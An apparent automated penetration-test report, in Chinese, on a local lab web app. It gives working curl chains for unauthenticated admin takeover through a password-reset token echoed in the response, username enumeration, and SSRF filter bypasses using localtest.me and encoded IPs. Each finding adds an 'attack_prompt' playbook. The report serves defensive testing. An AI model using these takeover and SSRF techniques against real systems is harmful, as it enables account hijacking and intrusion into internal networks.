# Round 4 Attack Report

- target: http://localhost:3000
- summary: 新增的**密码找回流程直接把 resetToken 明文回显在 HTTP 响应里** → 未认证即可对任意用户（含 admin）发起找回、拿到 token、重置口令、登录，**零前提管理员账号接管**（已端到端复现，并已把 admin 口令还原回 admin123）。搜索越权（VULN-012）与分享 token（VULN-014）本轮真修好了。但 **SSRF 第三次仍未修透**：`*.nip.io`/八进制/IPv4-mapped 都拦了，却仍能用「纯 DNS 域名解析到回环」的 `localtest.me` 直达内网——校验始终在比对主机名字符串，而非「解析出 IP 再判私网段」。另发现找回接口是**用户名枚举**oracle。
- findings_count: 2 new (VULN-015 critical / VULN-016 low) + VULN-013 仍未修复（high, 新绕过）

## Regression（Round 3 复测结论）

| VULN | 点 | 结论 | 证据 |
|------|----|------|------|
| VULN-012 搜索越权 | GET /api/notes/search | ✅ fixed | mallory 搜 `topsecret_zeta` 只返回自己的 note；空 `q` 也只返回自己 |
| VULN-014 分享 token | share / shared | ✅ fixed | token 变 64 hex(256-bit)；shared 视图只回 `{title,body,createdAt}`，无 userId/id/附件 |
| VULN-013 SSRF | POST /api/notes/import | ❌ **still open** | `nip.io`/`0177.0.0.1`/`[::ffff:7f00:1]` 已拦，但 `localtest.me:3000` 仍打到内网回显 `{"status":"ok"}`（见下） |

## Findings

### [VULN-015] 密码找回 token 明文回显 → 未认证任意账号接管（含 admin）
- severity: critical
- endpoint: POST /api/forgot-password + POST /api/reset-password
- repro:
  ```bash
  # 1) 任何人（无需登录）对任意用户名申请找回，token 直接回显
  curl -s -X POST http://localhost:3000/api/forgot-password -H 'Content-Type: application/json' \
    -d '{"username":"admin"}'
  # -> {"resetToken":"00a548f1fdf2284d"}
  # 2) 用该 token 重置 admin 口令
  curl -s -X POST http://localhost:3000/api/reset-password -H 'Content-Type: application/json' \
    -d '{"token":"00a548f1fdf2284d","newPassword":"pwned123"}'
  # -> {"ok":true}
  # 3) 用新口令登录 admin
  curl -s -X POST http://localhost:3000/api/login -H 'Content-Type: application/json' \
    -d '{"username":"admin","password":"pwned123"}'
  # -> {"token":"...","user":{"id":1,"username":"admin","role":"admin"}}
  ```
- evidence: 三步端到端复现，成功以 admin 身份登录。resetToken 为 16 hex（64-bit），单次有效（复用报 `invalid token`）——但**熵与单次性都无意义，因为 token 被直接返回给请求者**。找回只凭 `username`、无任何带外投递（邮箱/短信）。
- impact: 任意未认证攻击者可接管系统内任意账号，包括管理员，进而拿到 admin 权限、`/api/admin/users` 全量用户列表等。这是最高危问题：重置凭据的全部安全性建立在「token 只有本人能收到」的前提上，而该前提被响应体直接打破。
- attack_prompt: 见到「找回密码/邮箱验证/一次性验证码/邀请」这类**带外凭据**流程，第一件事就是看**触发接口的 HTTP 响应里是否直接带回了本该走邮箱/短信的 token/验证码/链接**。若返回了（字段名常见 `resetToken`/`code`/`otp`/`verifyLink`），即为致命：`forgot-password{username:目标}` 拿 token → `reset-password{token,新口令}` → 登录，零前提接管。附带检查：token 是否与用户绑定、是否单次、是否过期、是否限速——但只要 token 出现在响应里，这些都无法挽救。用 `admin`/`administrator`/内置账号作目标验证最高影响。

### [VULN-016] 找回接口用户名枚举（POST /api/forgot-password）
- severity: low
- endpoint: POST /api/forgot-password
- repro:
  ```bash
  curl -s -X POST http://localhost:3000/api/forgot-password -H 'Content-Type: application/json' -d '{"username":"admin"}'
  # -> {"resetToken":"..."}   （存在）
  curl -s -X POST http://localhost:3000/api/forgot-password -H 'Content-Type: application/json' -d '{"username":"nosuchuser999"}'
  # -> {"error":"user not found"}   （不存在）
  ```
- evidence: 存在用户返回 token 对象，不存在用户返回 `{"error":"user not found"}`，响应差异明确，未认证可批量枚举有效用户名。
- impact: 攻击者可离线枚举/确认系统内存在的用户名，为口令喷洒、社工、定向攻击提供目标清单。（本轮因 VULN-015 已能直接接管，枚举属次要；但即使 VULN-015 修好，此枚举仍独立存在。）
- attack_prompt: 对任何「输入用户名/邮箱」的未认证接口（登录、注册、找回、检查可用性），用一个已知存在值与一个随机不存在值分别请求，对比响应体/状态码/响应时长是否有差异。有差异即用户枚举 oracle。找回类接口的正确行为是无论用户是否存在都返回相同的中性提示（“若该账号存在，我们已发送邮件”）。

### [VULN-013 (仍未修复)] SSRF：纯 DNS 域名解析到回环仍可绕过（POST /api/notes/import）
- severity: high
- endpoint: POST /api/notes/import
- status_note: Round 3 首次报告，Round 4 第二次绕过；根因未变。
- repro:
  ```bash
  # 本轮新拦截（好）：主机名内嵌 IP / 八进制 / IPv4-mapped 都被拦
  curl ... -d '{"url":"http://127.0.0.1.nip.io:3000/api/health"}'   # failed to fetch url
  curl ... -d '{"url":"http://0177.0.0.1:3000/api/health"}'         # failed to fetch url
  curl ... -d '{"url":"http://[::ffff:7f00:1]:3000/api/health"}'    # failed to fetch url
  # 仍可绕过：主机名里没有 IP、纯靠 DNS 解析到 127.0.0.1
  curl -s -X POST http://localhost:3000/api/notes/import -H 'Content-Type: application/json' \
    -H "Authorization: Bearer $MAL" -d '{"url":"http://localtest.me:3000/api/health"}'
  # -> body = {"status":"ok"}  （服务器打到本机内网并回显）
  ```
- evidence: `localtest.me`（公共域名，A 记录指向 127.0.0.1，主机名字符串中不含任何 IP）导入成功，回显本应用 `/api/health` 的 `{"status":"ok"}`。说明校验仍是「对主机名字符串做模式匹配（IP 字面量/`*.nip.io` 等）」，而没有做「解析 DNS → 拿到真实 IP → 判断是否落在私网/回环段 → 用该 IP 直连并禁跟随重定向」。
- impact: SSRF 仍可达内网/回环服务并回显响应体。攻击者可注册任意「解析到内网」的域名（或用 localtest.me、自建 DNS、DNS rebinding），继续探测内网、访问只信任 localhost 的服务、云环境打元数据端点。
- attack_prompt: 判断 SSRF 防护是「字符串黑名单」还是「解析后按 IP 段判定」的决定性测法：用一个**主机名里不含任何 IP、但 DNS 解析到内网**的域名（`localtest.me`→127.0.0.1、自控域名的 A 记录指向目标内网 IP、`spoofed.<collab>`）。若这种域名能打通，就证明它只在文本层拦 IP，没做「解析→判段→连接（并 pin 住已校验 IP）」，属未修透。配合 30x 重定向到内网、DNS rebinding(TTL0) 进一步验证「校验时机」缺陷。
- status: open

## Notes for Builder
- 真修好的：搜索归属过滤（VULN-012）、分享 token 熵+字段收敛（VULN-014）、以及本轮对 SSRF 又补了一批 IP 写法拦截——方向对，但层次仍不对。
- 本轮两个要害：
  1. **带外凭据被同步返回**：`forgot-password` 把 `resetToken` 放进响应体，等于把「只有本人能收到」的假设直接作废 → 任意账号接管。这是设计层面的严重缺陷，与 token 熵/单次/绑定都无关。
  2. **SSRF 第三次仍可绕过**：连续三轮都在补主机名字符串的匹配规则，而不是改成「解析出 IP 再按段判定」。建议从「校验方式」而非「再加一条黑名单」入手。
- 附带：`forgot-password` 对不存在用户直接报错，形成用户名枚举（VULN-016）。
- 说明：PoC 期间我曾把 admin 口令改成 pwned123 以证明接管，**已通过同一流程还原为 admin123**（当前 `admin/admin123` 可正常登录）；victim 口令在 token-复用测试中被改为 `first`。未做其他破坏性操作。全程未读 app/ 源码、package.json、.git。
